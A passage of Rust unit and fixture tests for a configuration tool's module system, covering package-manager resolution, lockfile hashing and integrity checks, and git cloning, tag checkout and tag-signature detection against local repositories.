        "ssh:// URLs should not match the github extraction"
    );
}

#[test]
fn extract_registry_name_trailing_slash() {
    assert_eq!(
        extract_registry_name("https://github.com/myorg/"),
        Some("myorg".to_string())
    );
}

// -----------------------------------------------------------------------
// resolve_package — bootstrappable manager
// -----------------------------------------------------------------------

#[test]
fn module_resolution_keeps_a_manager_whose_bootstrap_plan_is_satisfiable() {
    let mgr = MockManager::new("cargo").unavailable().bootstrappable();
    let managers = make_manager_map(&[("cargo", &mgr)]);
    let platform = linux_ubuntu_platform();

    let entry = ModulePackageEntry {
        name: "ripgrep".into(),
        prefer: vec!["cargo".into()],
        ..Default::default()
    };

    let result = resolve_package(&entry, "test", &platform, &managers, None)
        .unwrap()
        .map(package_of)
        .unwrap();
    assert_eq!(result.manager, "cargo");
    assert_eq!(result.canonical_name, "ripgrep");
    // Bootstrappable managers can't query version yet
    assert!(
        result.version.is_none(),
        "bootstrappable manager should not have version"
    );
}

#[test]
fn resolve_package_skips_an_unavailable_manager_that_plans_no_bootstrap() {
    // The candidate predicate reads the manager's PLAN, not its presence: an
    // unavailable manager that can be provisioned stays in the running, one that
    // cannot is passed over for the next preference.
    let cargo = MockManager::new("cargo").unavailable();
    let brew = MockManager::new("brew").with_package("ripgrep", "14.1.0");
    let managers = make_manager_map(&[("cargo", &cargo), ("brew", &brew)]);
    let platform = linux_ubuntu_platform();

    let entry = ModulePackageEntry {
        name: "ripgrep".into(),
        prefer: vec!["cargo".into(), "brew".into()],
        ..Default::default()
    };

    let result = resolve_package(&entry, "test", &platform, &managers, None)
        .unwrap()
        .map(package_of)
        .unwrap();
    assert_eq!(result.manager, "brew");
}

// -----------------------------------------------------------------------
// resolve_package — deny + script interaction
// -----------------------------------------------------------------------

#[test]
fn resolve_package_deny_script_still_works() {
    // Denying a regular manager should still allow "script" if it's in prefer
    let brew = MockManager::new("brew").with_package("tool", "1.0.0");
    let managers = make_manager_map(&[("brew", &brew)]);
    let platform = macos_platform();

    let entry = ModulePackageEntry {
        name: "tool".into(),
        prefer: vec!["brew".into(), "script".into()],
        deny: vec!["brew".into()],
        script: Some("install.sh".into()),
        ..Default::default()
    };

    let result = resolve_package(&entry, "test", &platform, &managers, None)
        .unwrap()
        .map(package_of)
        .unwrap();
    assert_eq!(result.manager, "script", "should fall through to script");
}

#[test]
fn resolve_package_deny_script_also_denied() {
    // If "script" itself is in the deny list, it should be filtered out
    let managers: HashMap<String, &dyn PackageManager> = HashMap::new();
    let platform = linux_ubuntu_platform();

    let entry = ModulePackageEntry {
        name: "tool".into(),
        prefer: vec!["script".into()],
        deny: vec!["script".into()],
        script: Some("install.sh".into()),
        ..Default::default()
    };

    let result = resolve_package(&entry, "test", &platform, &managers, None);
    assert!(
        result.is_err(),
        "denying script should make package unresolvable"
    );
}

// -----------------------------------------------------------------------
// save_lockfile and load_lockfile — multiple entries
// -----------------------------------------------------------------------

#[test]
fn lockfile_multiple_entries_roundtrip() {
    let dir = tempfile::tempdir().unwrap();
    let lockfile = ModuleLockfile {
        modules: vec![
            ModuleLockEntry {
                name: "nvim".into(),
                url: "https://github.com/user/nvim.git@v1.0".into(),
                pinned_ref: "v1.0".into(),
                commit: "aaa111".into(),
                integrity: "sha256:aaaa".into(),
                subdir: None,
            },
            ModuleLockEntry {
                name: "tmux".into(),
                url: "https://github.com/user/tmux.git@v2.0".into(),
                pinned_ref: "v2.0".into(),
                commit: "bbb222".into(),
                integrity: "sha256:bbbb".into(),
                subdir: Some("tmux-config".into()),
            },
            ModuleLockEntry {
                name: "zsh".into(),
                url: "https://github.com/user/zsh.git@v3.0".into(),
                pinned_ref: "v3.0".into(),
                commit: "ccc333".into(),
                integrity: "sha256:cccc".into(),
                subdir: None,
            },
        ],
    };

    save_lockfile(dir.path(), &lockfile).unwrap();
    let loaded = load_lockfile(dir.path()).unwrap();

    assert_eq!(loaded.modules.len(), 3);
    assert_eq!(loaded.modules[0].name, "nvim");
    assert_eq!(loaded.modules[1].name, "tmux");
    assert_eq!(loaded.modules[1].subdir, Some("tmux-config".into()));
    assert_eq!(loaded.modules[2].name, "zsh");
    assert_eq!(loaded.modules[2].commit, "ccc333");
}

// -----------------------------------------------------------------------
// hash_module_contents — nested directories
// -----------------------------------------------------------------------

#[test]
fn hash_module_contents_nested_dirs() {
    let dir = tempfile::tempdir().unwrap();
    let nested = dir.path().join("config").join("lua").join("plugins");
    std::fs::create_dir_all(&nested).unwrap();
    std::fs::write(dir.path().join("module.yaml"), "name: test\n").unwrap();
    std::fs::write(nested.join("init.lua"), "-- plugins\n").unwrap();
    std::fs::write(dir.path().join("config").join("options.lua"), "-- opts\n").unwrap();

    let hash = hash_module_contents(dir.path()).unwrap();
    assert!(hash.starts_with("sha256:"));

    // Verify determinism
    let hash2 = hash_module_contents(dir.path()).unwrap();
    assert_eq!(hash, hash2);

    // Adding a file should change the hash
    std::fs::write(nested.join("extra.lua"), "-- extra\n").unwrap();
    let hash3 = hash_module_contents(dir.path()).unwrap();
    assert_ne!(hash, hash3, "adding a file should change the hash");
}

#[test]
fn hash_module_contents_nested_rel_keys_are_posix() {
    // The integrity digest keys each file by its module-relative path. That key
    // MUST be byte-identical across operating systems, so a nested file's key is
    // always `/`-separated (`templates/x.conf`) — never `\`-separated. A native
    // `to_string_lossy()` key would render `templates\x.conf` on Windows and
    // silently fork the digest for identical module bytes; this test fails the
    // moment the fold regresses.
    use super::lockfile::collect_files_for_hash;

    let dir = tempfile::tempdir().unwrap();
    let mod_dir = dir.path().join("nested");
    std::fs::create_dir_all(mod_dir.join("templates")).unwrap();
    std::fs::write(mod_dir.join("module.yaml"), "name: nested\n").unwrap();
    std::fs::write(mod_dir.join("templates").join("x.conf"), "key = value\n").unwrap();

    // Assert the exact rel-path key the digest is built from: the nested file
    // keys with a forward slash on every platform, and no key contains `\`.
    let mut entries: Vec<(String, std::path::PathBuf)> = Vec::new();
    collect_files_for_hash(&mod_dir, &mod_dir, &mut entries).unwrap();
    let keys: Vec<&str> = entries.iter().map(|(k, _)| k.as_str()).collect();
    assert!(
        keys.contains(&"templates/x.conf"),
        "nested file must key as forward-slash `templates/x.conf` on all OSes, got {keys:?}"
    );
    assert!(
        !keys.iter().any(|k| k.contains('\\')),
        "no integrity key may contain a backslash separator, got {keys:?}"
    );

    // The resulting digest is stable AND equals the one computed from
    // forward-slash keys — i.e. the fold is load-bearing, not incidental.
    let hash = hash_module_contents(&mod_dir).unwrap();
    assert_eq!(hash, hash_module_contents(&mod_dir).unwrap());

    let mut expected_input = Vec::new();
    // Sorted lexicographically, matching hash_module_contents: `module.yaml` <
    // `templates/x.conf`.
    for (rel, content) in [
        ("module.yaml", "name: nested\n"),
        ("templates/x.conf", "key = value\n"),
    ] {
        expected_input.extend_from_slice(rel.as_bytes());
        expected_input.push(0);
        expected_input.extend_from_slice(content.as_bytes());
        expected_input.push(0);
    }
    assert_eq!(
        hash,
        crate::sha256_digest(&expected_input),
        "digest must equal the one computed from forward-slash keys"
    );
}

#[test]
fn hash_module_contents_streams_a_file_larger_than_its_read_buffer() {
    // A persisted `modules.lock` integrity value has to keep verifying, so the
    // streamed digest must be byte-identical to the buffered
    // `<rel>\0<contents>\0` concatenation it replaced — including across the
    // internal chunk boundary, which is where a hasher fed the whole scratch
    // buffer instead of `&buf[..read]` would diverge. The payload is
    // deliberately not a multiple of the chunk size so the final short read is
    // exercised too.
    let dir = tempfile::tempdir().unwrap();
    let mod_dir = dir.path().join("big");
    std::fs::create_dir_all(&mod_dir).unwrap();

    let big: Vec<u8> = (0..(64 * 1024 * 2 + 517))
        .map(|i| (i % 251) as u8)
        .collect();
    std::fs::write(mod_dir.join("blob.bin"), &big).unwrap();
    std::fs::write(mod_dir.join("module.yaml"), "name: big\n").unwrap();

    let mut expected_input = Vec::new();
    // Sorted lexicographically: `blob.bin` < `module.yaml`.
    expected_input.extend_from_slice(b"blob.bin");
    expected_input.push(0);
    expected_input.extend_from_slice(&big);
    expected_input.push(0);
    expected_input.extend_from_slice(b"module.yaml");
    expected_input.push(0);
    expected_input.extend_from_slice(b"name: big\n");
    expected_input.push(0);

    assert_eq!(
        hash_module_contents(&mod_dir).unwrap(),
        crate::sha256_digest(&expected_input),
        "the streamed digest must equal the buffered concatenation, or every existing lockfile entry stops verifying"
    );
}

// -----------------------------------------------------------------------
// verify_lockfile_integrity — subdir handling
// -----------------------------------------------------------------------

#[test]
fn verify_lockfile_integrity_with_subdir() {
    let cache_base = tempfile::tempdir().unwrap();
    let url = "https://example.com/multi.git@v1.0";
    let cache_dir = git_checkout_dir(
        cache_base.path(),
        "https://example.com/multi.git",
        Some(LOCKED_COMMIT),
    )
    .unwrap();
    let subdir_path = cache_dir.join("nvim");
    std::fs::create_dir_all(&subdir_path).unwrap();
    std::fs::write(subdir_path.join("module.yaml"), "test content\n").unwrap();

    let actual_integrity = hash_module_contents(&subdir_path).unwrap();

    let entry = ModuleLockEntry {
        name: "nvim".into(),
        url: url.into(),
        pinned_ref: "v1.0".into(),
        commit: LOCKED_COMMIT.into(),
        integrity: actual_integrity,
        subdir: Some("nvim".into()),
    };

    let result = verify_lockfile_integrity(&entry, cache_base.path());
    assert!(
        result.is_ok(),
        "integrity check with subdir should pass: {:?}",
        result.unwrap_err()
    );
}

// -----------------------------------------------------------------------
// load_modules — skips non-dirs and dirs without module.yaml
// -----------------------------------------------------------------------

#[test]
fn load_modules_skips_files_in_modules_dir() {
    let dir = tempfile::tempdir().unwrap();
    let modules_dir = dir.path().join("modules");
    std::fs::create_dir_all(&modules_dir).unwrap();
    // Create a regular file in modules/ (not a directory)
    std::fs::write(modules_dir.join("README.md"), "# modules").unwrap();
    // Create a directory without module.yaml
    std::fs::create_dir(modules_dir.join("empty-dir")).unwrap();
    // Create a valid module
    let valid = modules_dir.join("valid");
    std::fs::create_dir(&valid).unwrap();
    std::fs::write(
        valid.join("module.yaml"),
        r#"
apiVersion: cfgd.io/v1alpha1
kind: Module
metadata:
  name: valid
spec: {}
"#,
    )
    .unwrap();

    let modules = load_modules(dir.path()).unwrap();
    assert_eq!(modules.len(), 1, "should only load the valid module");
    assert!(modules.contains_key("valid"));
}

// -----------------------------------------------------------------------
// is_git_source — edge cases
// -----------------------------------------------------------------------

#[test]
fn is_git_source_edge_cases() {
    assert!(is_git_source("http://github.com/user/repo.git"));
    assert!(!is_git_source(""));
    assert!(!is_git_source("/absolute/path"));
    assert!(!is_git_source("relative/path"));
    assert!(is_git_source("ssh://user@host/repo"));
}

// -----------------------------------------------------------------------
// parse_git_source — ssh:// scheme
// -----------------------------------------------------------------------

#[test]
fn parse_git_source_ssh_scheme_with_tag() {
    let src = parse_git_source("ssh://git@github.com/user/repo.git@v1.0").unwrap();
    assert_eq!(src.repo_url, "ssh://git@github.com/user/repo.git");
    assert_eq!(src.tag, Some("v1.0".into()));
}

#[test]
fn parse_git_source_ssh_scheme_with_subdir() {
    let src = parse_git_source("ssh://git@github.com/user/repo.git//config@v2.0").unwrap();
    assert_eq!(src.repo_url, "ssh://git@github.com/user/repo.git");
    assert_eq!(src.subdir, Some("config".into()));
    assert_eq!(src.tag, Some("v2.0".into()));
}

// -----------------------------------------------------------------------
// resolve_subdir — nested subdirectory
// -----------------------------------------------------------------------

#[test]
fn resolve_subdir_nested_path() {
    let base = PathBuf::from("/cache/abc123");
    let result = resolve_subdir(base, &Some("configs/nvim".to_string()), "test", "url").unwrap();
    assert_eq!(result, PathBuf::from("/cache/abc123/configs/nvim"));
}

// -----------------------------------------------------------------------
// diff_module_specs — prefer list changes
// -----------------------------------------------------------------------

#[test]
fn diff_module_specs_prefer_list_change_not_tracked() {
    // Changes to prefer lists on existing packages are not tracked
    // (only name, minVersion are compared)
    let old = make_loaded_module(
        "test",
        ModuleSpec {
            packages: vec![ModulePackageEntry {
                name: "neovim".into(),
                prefer: vec!["brew".into()],
                ..Default::default()
            }],
            ..Default::default()
        },
    );
    let new = make_loaded_module(
        "test",
        ModuleSpec {
            packages: vec![ModulePackageEntry {
                name: "neovim".into(),
                prefer: vec!["apt".into(), "snap".into()],
                ..Default::default()
            }],
            ..Default::default()
        },
    );
    let changes = diff_module_specs(&old, &new, "->");
    assert_eq!(
        changes,
        vec![SpecChange::of(Role::Info, "(no spec changes)")],
        "prefer list changes are not tracked"
    );
}

// -----------------------------------------------------------------------
// dependency_order — MAX_MODULES limit
// -----------------------------------------------------------------------

#[test]
fn dependency_order_exceeds_module_count_limit() {
    // Build more than MAX_MODULES (500) independent modules
    let mut modules = HashMap::new();
    let mut requested = Vec::new();
    for i in 0..501 {
        let name = format!("mod{i:04}");
        modules.insert(
            name.clone(),
            LoadedModule {
                version: None,
                name: name.clone(),
                spec: ModuleSpec::default(),
                dir: PathBuf::from(format!("/fake/{name}")),
                origin: None,
            },
        );
        requested.push(name);
    }
    let result = resolve_dependency_order(&requested, &modules);
    assert!(
        result.is_err(),
        "should fail when exceeding module count limit"
    );
    let err = result.unwrap_err().to_string();
    assert!(
        err.contains("500") || err.contains("exceeds"),
        "error should mention the limit: {err}"
    );
}

// -----------------------------------------------------------------------
// git2 fixture-backed tests — get_head_commit_sha / open_repo /
// check_tag_signature / checkout_ref
// -----------------------------------------------------------------------

mod git_fixture_tests {
    use super::super::git::{
        TagSignatureStatus, check_tag_signature, checked_out_commit, fetch_existing_repo,
        fetch_git_source, get_head_commit_sha, git_cache_dir, git_checkout_dir, open_repo,
        parse_git_source,
    };
    use crate::config::ModuleLockEntry;
    use crate::modules::GitSource;
    use crate::output::Printer;
    use std::path::Path;

    fn init_repo_with_commit(dir: &Path) -> (git2::Repository, git2::Oid) {
        let repo = git2::Repository::init(dir).unwrap();
        std::fs::write(dir.join("README.md"), "hi").unwrap();
        let mut index = repo.index().unwrap();
        index.add_path(std::path::Path::new("README.md")).unwrap();
        index.write().unwrap();
        let tree_id = index.write_tree().unwrap();
        let tree = repo.find_tree(tree_id).unwrap();
        let sig = git2::Signature::now("t", "t@example.com").unwrap();
        let commit_id = repo
            .commit(Some("HEAD"), &sig, &sig, "initial", &tree, &[])
            .unwrap();
        drop(tree);
        (repo, commit_id)
    }

    /// Add a second commit on top of HEAD with `path → contents`.
    /// Returns the new commit's OID.
    fn add_commit(repo: &git2::Repository, rel_path: &str, contents: &str) -> git2::Oid {
        let workdir = repo.workdir().unwrap();
        if let Some(parent) = std::path::Path::new(rel_path).parent()
            && !parent.as_os_str().is_empty()
        {
            std::fs::create_dir_all(workdir.join(parent)).unwrap();
        }
        std::fs::write(workdir.join(rel_path), contents).unwrap();
        let mut index = repo.index().unwrap();
        index.add_path(std::path::Path::new(rel_path)).unwrap();
        index.write().unwrap();
        let tree_id = index.write_tree().unwrap();
        let tree = repo.find_tree(tree_id).unwrap();
        let parent_commit = repo.head().unwrap().peel_to_commit().unwrap();
        let sig = git2::Signature::now("t", "t@example.com").unwrap();
        repo.commit(
            Some("HEAD"),
            &sig,
            &sig,
            &format!("add {rel_path}"),
            &tree,
            &[&parent_commit],
        )
        .unwrap()
    }

    /// Build a `file://` URL for a local repo path. git CLI and libgit2 both
    /// understand this scheme as a local-source clone.
    fn file_url(p: &Path) -> String {
        crate::test_helpers::file_url(p)
    }

    #[test]
    fn get_head_commit_sha_returns_real_head_sha() {
        // Pins the contract: cfgd uses the SHA returned here as the
        // module lockfile's pinned commit. Format MUST be the 40-char
        // hex git2 oid (no `commit ` prefix, no leading whitespace).
        let dir = tempfile::tempdir().unwrap();
        let (_repo, commit_id) = init_repo_with_commit(dir.path());

        let sha = get_head_commit_sha(dir.path()).unwrap();
        assert_eq!(sha, commit_id.to_string());
        assert_eq!(sha.len(), 40);
        assert!(sha.chars().all(|c| c.is_ascii_hexdigit()));
    }

    #[test]
    fn get_head_commit_sha_errors_when_path_is_not_a_repo() {
        let dir = tempfile::tempdir().unwrap();
        // empty dir — no .git
        let err = get_head_commit_sha(dir.path()).unwrap_err();
        let msg = err.to_string();
        assert!(
            msg.contains("cannot open repo") || msg.contains("repo"),
            "error should reference repo-open failure, got: {msg}"
        );
    }

    #[test]
    fn get_head_commit_sha_errors_when_repo_has_no_commits_yet() {
        // Different from "not a repo": this is a valid repo (init succeeded,
        // .git/ exists, open_repo Ok) but HEAD has never resolved because no
        // commit has been made. Pin the contract that the open-vs-empty
        // failures don't collapse into the same error message — each gives
        // operators a distinct triage signal.
        let dir = tempfile::tempdir().unwrap();
        let _repo = git2::Repository::init(dir.path()).unwrap();

        let err = get_head_commit_sha(dir.path()).unwrap_err();
        let msg = err.to_string();
        assert!(
            msg.contains("HEAD") || msg.contains("head"),
            "error must point at HEAD-read failure, distinct from 'not a repo': {msg}"
        );
    }

    #[test]
    fn open_repo_errors_with_module_and_url_context() {
        // open_repo wraps git2's error into ModuleError::GitFetchFailed with
        // the module/url propagated — so cfgd's diagnostics show which
        // module hit the open failure, not just "not a repo."
        let dir = tempfile::tempdir().unwrap();
        let err = match open_repo(dir.path(), "my-mod", "https://example/x.git") {
            Ok(_) => panic!("expected open_repo to fail on empty dir"),
            Err(e) => e,
        };
        let msg = err.to_string();
        assert!(
            msg.contains("my-mod") || msg.contains("example") || msg.contains("repo"),
            "error must mention module name, url, or open failure: {msg}"
        );
    }

    #[test]
    fn check_tag_signature_returns_tag_not_found_for_missing_tag() {
        let dir = tempfile::tempdir().unwrap();
        let (_repo, _) = init_repo_with_commit(dir.path());

        let status = check_tag_signature(dir.path(), "no-such-tag", "mod").unwrap();
        assert_eq!(status, TagSignatureStatus::TagNotFound);
    }

    #[test]
    fn check_tag_signature_returns_lightweight_for_unannotated_tag() {
        let dir = tempfile::tempdir().unwrap();
        let (repo, commit_id) = init_repo_with_commit(dir.path());
        let commit = repo.find_commit(commit_id).unwrap();
        // Lightweight tag — no annotation, no signature.
        repo.tag_lightweight("v1.0", commit.as_object(), false)
            .unwrap();

        let status = check_tag_signature(dir.path(), "v1.0", "mod").unwrap();
        assert_eq!(status, TagSignatureStatus::LightweightTag);
    }

    #[test]
    fn check_tag_signature_returns_unsigned_for_annotated_tag_without_signature() {
        let dir = tempfile::tempdir().unwrap();
        let (repo, commit_id) = init_repo_with_commit(dir.path());
        let commit = repo.find_commit(commit_id).unwrap();
        let sig = git2::Signature::now("t", "t@example.com").unwrap();
        repo.tag("v1.0", commit.as_object(), &sig, "release notes", false)
            .unwrap();

        let status = check_tag_signature(dir.path(), "v1.0", "mod").unwrap();
        assert_eq!(status, TagSignatureStatus::Unsigned);
    }

    #[test]
    fn check_tag_signature_detects_pgp_signature_in_annotated_tag_message() {
        // This emulates what `git tag -s` writes: the PGP block is
        // embedded in the annotated-tag message. cfgd's policy gate
        // (allow_unsigned=false) trusts this detection — so the marker
        // string MUST stay aligned with what git/gpg actually writes.
        let dir = tempfile::tempdir().unwrap();
        let (repo, commit_id) = init_repo_with_commit(dir.path());
        let commit = repo.find_commit(commit_id).unwrap();
        let sig = git2::Signature::now("t", "t@example.com").unwrap();
        let msg = "release\n\n-----BEGIN PGP SIGNATURE-----\nfake-sig-bytes\n-----END PGP SIGNATURE-----\n";
        repo.tag("v1.0", commit.as_object(), &sig, msg, false)
            .unwrap();

        let status = check_tag_signature(dir.path(), "v1.0", "mod").unwrap();
        assert_eq!(status, TagSignatureStatus::SignaturePresent);
    }

    #[test]
    fn check_tag_signature_detects_ssh_signature_in_annotated_tag_message() {
        let dir = tempfile::tempdir().unwrap();
        let (repo, commit_id) = init_repo_with_commit(dir.path());
        let commit = repo.find_commit(commit_id).unwrap();
        let sig = git2::Signature::now("t", "t@example.com").unwrap();
        let msg = "release\n\n-----BEGIN SSH SIGNATURE-----\nfake\n-----END SSH SIGNATURE-----\n";
        repo.tag("v1.0", commit.as_object(), &sig, msg, false)
            .unwrap();

        let status = check_tag_signature(dir.path(), "v1.0", "mod").unwrap();
        assert_eq!(status, TagSignatureStatus::SignaturePresent);
    }

    // ========================================================================
    // fetch_git_source — local file:// fixture
    //
    // These tests exercise clone_repo, fetch_existing_repo, and checkout_ref
    // end-to-end against a real on-disk source repo, addressed via
    // `file:///tmp/...`. Both git CLI and libgit2 understand file://, so the
    // CI environment doesn't need a network reachable host.
    // ========================================================================

    #[test]
    fn fetch_git_source_clones_local_file_url_into_cache() {
        let src_dir = tempfile::tempdir().unwrap();
        let (_repo, src_commit) = init_repo_with_commit(src_dir.path());

        let cache = tempfile::tempdir().unwrap();
        let (printer, _) = Printer::for_test();
        let git_src = GitSource {
            repo_url: file_url(src_dir.path()),
            tag: None,
            git_ref: None,
            subdir: None,
        };

        let dest = fetch_git_source(&git_src, cache.path(), "mymod", &printer).unwrap();

        // Cache directory holds the cloned repo; resolved path == cache root
        // (no subdir requested).
        assert!(
            dest.join(".git").exists() || dest.join("HEAD").exists(),
            "clone destination should contain a git repo"
        );
        assert!(dest.join("README.md").exists());

        // HEAD of the clone matches the source HEAD commit SHA exactly —
        // this is the contract cfgd's lockfile relies on.
        let cloned_head = get_head_commit_sha(&dest).unwrap();
        assert_eq!(cloned_head, src_commit.to_string());
    }

    #[test]
    fn a_second_resolve_fetches_the_cached_repository_and_deploys_its_new_tip() {
        // The first call clones; the second must take the `.git`-exists branch
        // through fetch_existing_repo and land the working tree on what that
        // transfer brought over. The window is pinned open-ended so the second
        // call really transfers — unpinned, it would be spared the fetch by
        // whatever the first call recorded, and the assertion would be about
        // the window rather than about the fetch path.
        let _window = crate::test_helpers::GitRefreshWindowGuard::always_expired();
        let src_dir = tempfile::tempdir().unwrap();
        let (src_repo, first_commit) = init_repo_with_commit(src_dir.path());

        let cache = tempfile::tempdir().unwrap();
        let (printer, _) = Printer::for_test();
        let git_src = GitSource {
            repo_url: file_url(src_dir.path()),
            tag: None,
            git_ref: None,
            subdir: None,
        };

        let dest1 = fetch_git_source(&git_src, cache.path(), "mymod", &printer).unwrap();
        assert_eq!(
            get_head_commit_sha(&dest1).unwrap(),
            first_commit.to_string()
        );

        let second = add_commit(&src_repo, "second.txt", "second");

        let dest2 = fetch_git_source(&git_src, cache.path(), "mymod", &printer).unwrap();
        assert_eq!(dest2, dest1, "cache path should be deterministic");
        assert_eq!(
            get_head_commit_sha(&dest2).unwrap(),
            second.to_string(),
            "an unpinned source deploys the tip its fetch brought over"
        );
        assert!(dest2.join("second.txt").exists());
    }

    #[test]
    fn fetch_git_source_checks_out_tag_after_clone() {
        // The source repo has a tag pointing at the initial commit. A
        // GitSource with tag="v1.0" should land the cache HEAD on the
        // tagged commit, not on whatever the default branch's tip is.
        let src_dir = tempfile::tempdir().unwrap();
        let (src_repo, first_commit) = init_repo_with_commit(src_dir.path());
        // Add a second commit AFTER the tag, so default-branch tip differs
        // from the tagged commit. If checkout_ref worked, HEAD must equal
        // the tagged commit (first_commit), not the default-branch tip.
        let first_commit_obj = src_repo.find_commit(first_commit).unwrap();
        src_repo
            .tag_lightweight("v1.0", first_commit_obj.as_object(), false)
            .unwrap();
        let _tip = add_commit(&src_repo, "later.txt", "after tag");

        let cache = tempfile::tempdir().unwrap();
        let (printer, _) = Printer::for_test();
        let git_src = GitSource {
            repo_url: file_url(src_dir.path()),
            tag: Some("v1.0".to_string()),
            git_ref: None,
            subdir: None,
        };

        let dest = fetch_git_source(&git_src, cache.path(), "mymod", &printer).unwrap();
        assert_eq!(
            checked_out_commit(cache.path(), &git_src).unwrap(),
            first_commit.to_string(),
            "a tag source checks out the commit the tag names"
        );
        assert!(
            !dest.join("later.txt").exists(),
            "the tagged checkout must not hold a file committed after the tag"
        );
    }

    #[test]
    fn fetch_git_source_returns_subdir_path_when_requested() {
        // GitSource with subdir=Some("docs") must return cache_root/docs.
        // (resolve_subdir doesn't require the subdir to physically exist;
        // its contract is just path-join + traversal validation.)
        let src_dir = tempfile::tempdir().unwrap();
        let (src_repo, _) = init_repo_with_commit(src_dir.path());
        let _ = add_commit(&src_repo, "docs/index.md", "# docs");

        let cache = tempfile::tempdir().unwrap();
        let (printer, _) = Printer::for_test();
        let git_src = GitSource {
            repo_url: file_url(src_dir.path()),
            tag: None,
            git_ref: None,
            subdir: Some("docs".to_string()),
        };

        let dest = fetch_git_source(&git_src, cache.path(), "mymod", &printer).unwrap();
        assert!(
            dest.ends_with("docs"),
            "returned path should end in the requested subdir, got: {dest:?}"
        );
        // And the subdir must physically exist in the clone since the test
        // created `docs/index.md` in source.
        assert!(dest.join("index.md").exists());
    }

    /// A module whose two `files:` entries come from one repository pinned by
    /// tag: the whole checkout, and its `docs` subdirectory. The second entry's
    /// fetch checks the pinned ref out again inside the same derivation.
    fn module_with_two_pinned_git_files(src: &Path) -> crate::modules::LoadedModule {
        use crate::config::{ModuleFileEntry, ModuleSpec};
        use crate::modules::LoadedModule;
        let entry = |source: String, target: &str| ModuleFileEntry {
            patch: None,
            source,
            target: target.into(),
            strategy: None,
            private: false,
            encryption: None,
            permissions: None,
        };
        let url = file_url(src);
        LoadedModule {
            version: None,
            name: "dots".into(),
            spec: ModuleSpec {
                files: vec![
                    entry(format!("{url}@v1.0"), "/home/user/.dots"),
                    entry(format!("{url}//docs@v1.0"), "/home/user/.docs"),
                ],
                ..Default::default()
            },
            dir: src.to_path_buf(),
            origin: None,
        }
    }

    fn tagged_repo_with_docs(dir: &Path) {
        let (repo, _) = init_repo_with_commit(dir);
        let docs = add_commit(&repo, "docs/index.md", "# docs");
        let commit = repo.find_commit(docs).unwrap();
        repo.tag_lightweight("v1.0", commit.as_object(), false)
            .unwrap();
    }

    #[test]
    #[serial_test::serial]
    fn two_file_entries_from_one_pinned_repository_leave_the_derivation_unchanged() {
        crate::test_helpers::with_test_env_var(
            crate::CFGD_ALLOW_LOCAL_SOURCES_ENV,
            Some("1"),
            || {
                let _window = crate::test_helpers::GitRefreshWindowGuard::always_expired();
                let src = tempfile::tempdir().unwrap();
                tagged_repo_with_docs(src.path());
                let module = module_with_two_pinned_git_files(src.path());
                let cache = tempfile::tempdir().unwrap();
                let (printer, _) = Printer::for_test();

                let rec = crate::ConfigInputRecorder::start();
                let resolved =
                    crate::modules::resolve_module_files(&module, cache.path(), &printer).unwrap();
                let inputs = rec.finish();

                let readme = resolved[0].source.join("README.md");
                assert!(
                    inputs.paths().any(|p| p == readme),
                    "a tracked working-tree file of the checkout is stamped: {:?}",
                    inputs.paths().collect::<Vec<_>>()
                );
                assert!(
                    inputs.unchanged(),
                    "the second entry's checkout of the same ref moved a stamped input: {:?}",
                    inputs.first_moved()
                );
            },
        );
    }

    #[test]
    #[serial_test::serial]
    fn an_edit_to_a_git_sourced_module_file_moves_the_derivation() {
        crate::test_helpers::with_test_env_var(
            crate::CFGD_ALLOW_LOCAL_SOURCES_ENV,
            Some("1"),
            || {
                let src = tempfile::tempdir().unwrap();
                tagged_repo_with_docs(src.path());
                let module = module_with_two_pinned_git_files(src.path());
                let cache = tempfile::tempdir().unwrap();
                let (printer, _) = Printer::for_test();

                let rec = crate::ConfigInputRecorder::start();
                let resolved =
                    crate::modules::resolve_module_files(&module, cache.path(), &printer).unwrap();
                let inputs = rec.finish();

                let page = resolved[1].source.join("index.md");
                std::fs::write(&page, "# docs, edited in the cache").unwrap();
                assert_eq!(
                    inputs.first_moved(),
                    Some(page.as_path()),
                    "an edit to a checked-out file the plan deploys moves its stamp"
                );
            },
        );
    }

    /// A repository tagged `v1.0` and `v2.0`, each tag holding its own
    /// `docs/index.md`; the default branch's tip is `v2.0`.
    fn repo_with_two_doc_tags(dir: &Path) -> git2::Repository {
        let (repo, _) = init_repo_with_commit(dir);
        for (tag, page) in [("v1.0", "# docs"), ("v2.0", "# docs, version two, longer")] {
            let id = add_commit(&repo, "docs/index.md", page);
            let commit = repo.find_commit(id).unwrap();
            repo.tag_lightweight(tag, commit.as_object(), false)
                .unwrap();
        }
        repo
    }

    #[test]
    #[serial_test::serial]
    fn two_pinned_refs_of_one_repository_each_read_their_own_bytes() {
        crate::test_helpers::with_test_env_var(
            crate::CFGD_ALLOW_LOCAL_SOURCES_ENV,
            Some("1"),
            || {
                let _window = crate::test_helpers::GitRefreshWindowGuard::always_expired();
                let src = tempfile::tempdir().unwrap();
                repo_with_two_doc_tags(src.path());
                let mut module = module_with_two_pinned_git_files(src.path());
                let url = file_url(src.path());
                module.spec.files[0].source = format!("{url}//docs@v1.0");
                module.spec.files[1].source = format!("{url}//docs@v2.0");
                let cache = tempfile::tempdir().unwrap();
                let (printer, _) = Printer::for_test();

                let rec = crate::ConfigInputRecorder::start();
                let resolved =
                    crate::modules::resolve_module_files(&module, cache.path(), &printer).unwrap();
                let inputs = rec.finish();

                assert!(
                    inputs.unchanged(),
                    "checking out v2.0 moved a file stamped for v1.0: {:?}",
                    inputs.first_moved()
                );
                let page = |i: usize| {
                    let text =
                        std::fs::read_to_string(resolved[i].source.join("index.md")).unwrap();
                    crate::normalize_line_endings(&text).into_owned()
                };
                assert_eq!(page(0), "# docs", "the v1.0 entry reads the v1.0 bytes");
                assert_eq!(page(1), "# docs, version two, longer");
            },
        );
    }

    #[test]
    #[serial_test::serial]
    fn a_pinned_entry_never_reads_the_working_tree_of_a_url_keyed_clone() {
        crate::test_helpers::with_test_env_var(
            crate::CFGD_ALLOW_LOCAL_SOURCES_ENV,
            Some("1"),
            || {
                let _window = crate::test_helpers::GitRefreshWindowGuard::always_expired();
                let src = tempfile::tempdir().unwrap();
                repo_with_two_doc_tags(src.path());
                let url = file_url(src.path());
                let cache = tempfile::tempdir().unwrap();
                // The layout 0.12.0 left behind: a clone keyed by URL alone,
                // its working tree at the default branch's tip.
                let clone_dir = git_cache_dir(cache.path(), &url);
                git2::Repository::clone(&url, &clone_dir).unwrap();
                let (printer, _) = Printer::for_test();

                let pinned = parse_git_source(&format!("{url}//docs@v1.0")).unwrap();
                let dest = fetch_git_source(&pinned, cache.path(), "docs", &printer).unwrap();

